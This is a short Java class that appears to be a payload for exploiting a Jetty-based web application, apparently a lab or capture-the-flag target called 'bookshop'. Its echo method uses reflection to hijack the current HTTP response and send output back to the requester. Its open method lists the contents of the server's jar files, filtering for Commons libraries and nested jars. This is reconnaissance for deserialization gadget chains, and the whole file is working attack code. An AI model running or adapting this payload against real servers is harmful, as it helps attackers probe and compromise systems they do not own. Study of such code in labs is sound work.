import java.util.zip.*;
import java.nio.charset.StandardCharsets;

public class ZipListCC2 {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes(StandardCharsets.UTF_8));
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    String[] jars = {"/opt/bookshop/cc.jar", "/opt/bookshop/random.jar", "/opt/bookshop/reflect.jar", "/opt/bookshop/lobby.jar"};
    StringBuilder sb = new StringBuilder();
    for (String j : jars) {
      sb.append("=== ").append(j).append(" ===\n");
      try (ZipFile z = new ZipFile(j)) {
        java.util.Enumeration<? extends ZipEntry> en = z.entries();
        while (en.hasMoreElements()) {
          String n = en.nextElement().getName();
          if (n.contains("commons") || n.contains("blueshark") || n.contains(".jar")) sb.append(n).append("\n");
        }
      } catch (Throwable t) { sb.append("ERR ").append(t.getClass().getSimpleName()).append("\n"); }
    }
    echo(sb.toString());
  }
}
